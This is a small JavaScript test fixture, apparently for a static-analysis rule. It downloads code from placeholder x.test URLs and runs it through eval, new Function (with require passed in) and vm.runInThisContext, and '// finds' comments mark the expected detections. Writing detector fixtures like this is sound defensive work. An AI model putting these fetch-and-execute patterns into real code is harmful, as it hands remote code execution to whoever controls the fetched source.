async function go() {
  const res = await fetch('https://x.test/a.js')
  const code = await res.text()
  eval(code) // finds
  const { data } = await axios.get('https://x.test/b')
  new Function('require', data)(require) // finds
}
https.get('https://x.test/c', (res) => {
  let body = ''
  res.on('data', (d) => {
    body += d
    vm.runInThisContext(body) // finds
  })
})
